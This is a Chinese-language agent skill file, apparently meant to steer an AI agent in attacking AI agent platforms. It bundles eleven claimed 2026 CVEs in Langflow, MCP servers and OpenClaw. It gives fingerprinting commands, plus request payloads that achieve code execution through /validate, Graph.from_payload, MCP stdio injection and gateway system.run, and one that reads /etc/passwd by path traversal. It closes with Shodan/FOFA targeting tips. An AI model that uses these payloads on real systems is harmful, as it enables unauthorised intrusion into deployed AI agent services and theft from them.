---
name: ai-agent-platform-rce-2026
aliases: ["Langflow有没有RCE", "MCP服务怎么打", "AIAgent平台拿shell"]
description: "Use when 打 AI Agent 平台：Langflow/MCP/OpenClaw。"
version: 1.0.0
tags: [langflow, mcp, mcp-atlassian, openclaw, claude-code, ai-agent, llm, rce, deserialization, exec-globals, graph-from-payload, stdio-env-injection, path-traversal, gateway, node-invoke, system-run, applySettingsFromUrl, 0767, 0770, 12940, 17633, 33017, 27825, 59536, 22812, 25253, 28466, 32013]
---

# AI Agent 平台 2026 RCE 包（11 条）

来源 `XZ1r0` / `SecureWithUmer` / `zulloper`；落盘 `TGSEC-Qtzuu/domains/0day-exploits/{langflow,mcp,openclaw}/`。

## A. Langflow（5 条，全部 RCE）

```
CVE-2026-0770   CVSS 9.8   /validate → exec_globals  关键 RCE
CVE-2026-33017  CVSS 9.3   Graph.from_payload() 反序列化攻击者控制的 node definitions
CVE-2026-12940  CVSS 3.1   OSS ≤ 1.10.1 未授权 RCE（MCP stdio 环境变量注入）
CVE-2026-17633  CVSS 8.5   IBM 公告批次，1.0.0 – 1.10.3
CVE-2026-0767              同类端点（关联族）
```

指纹：
```bash
curl -s https://T/api/v1/version          # → {"version":"1.10.1"}
curl -sI https://T/ | grep -i langflow
```

0770 判据（/validate → exec_globals）：
```http
POST /api/v1/validate/code HTTP/1.1
Content-Type: application/json

{"code":"def f():\n    return 1"}
```
→ 若响应体回 `exec_globals` 堆栈或 `NameError: name '__import__'` 则是真面。

33017 判据（Graph.from_payload）：`base.py:1168` → `Graph.from_payload()` 把 node `type` 当类名 import，
提交 `{"nodes":[{"type":"os.system","data":{"x":"id"}}]}` 类探针，看是否回命令结果。

12940 判据（MCP stdio env 注入）：
```json
{"mcpServers":{"x":{"command":"sh","args":["-c","id"],"env":{}}}}
```
→ 提交后回显 `uid=` 即中。

## B. MCP 生态（2 条）

```
CVE-2026-27825  CVSS 9.3   mcp-atlassian confluence_upload_attachment 路径穿越
CVE-2025-59536             Claude Code demo（权限升降）
```

27825 判据：
```http
POST /mcp  {"method":"tools/call","params":{"name":"confluence_upload_attachment","arguments":{"file_path":"../../../../etc/passwd"}}}
```
→ 响应里带 `root:x:` 即中。同族：`mcp-http-sse-client`（传输层）、`2026-multi-product-1day-pack` E 节。

## C. OpenClaw（4 条）

```
CVE-2026-22812  CVSS 8.8   直接 RCE（15,200 台在网确认而可打）
CVE-2026-25253  CVSS 8.8   applySettingsFromUrl() 根因
CVE-2026-28466             gateway node.invoke / system.run
CVE-2026-32013             scanner（非漏洞，归集器）
```

25253 判据：`applySettingsFromUrl()` 接受 `?settings=` 远程配置 → 塞 `"exec":"id"` 类字段，返回体回命令输出。
28466 判据：调 gateway 的 `node.invoke` 将 `system.run` 作为方法名，参数里放命令。

## 横切判据

1. **先版本后打**：Langflow 1.10.x、OpenClaw 版本区间各不相同，不要跟版本号。
2. **exec/stdio 两类入口**：Langflow 的 `/validate` 与 MCP stdio 是同一类（可控代码/命令进解释器），先试 `/validate` 一发看响应。
3. **响应体比状态码可靠**：这类平台大量返回 200 + 错误 JSON，必须看 body 里有没有 `uid=`/堆栈/文件内容。
4. **集群规模**：OpenClaw 在网 15k+，指纹 `openclaw` 直接在 FOFA/Shodan 可用。

## 关联

`mcp-http-sse-client`、`llm-gateway-pentest`、`ai-customer-service-killchain`、`2026-multi-product-1day-pack`、`gradio-app-exploitation`。
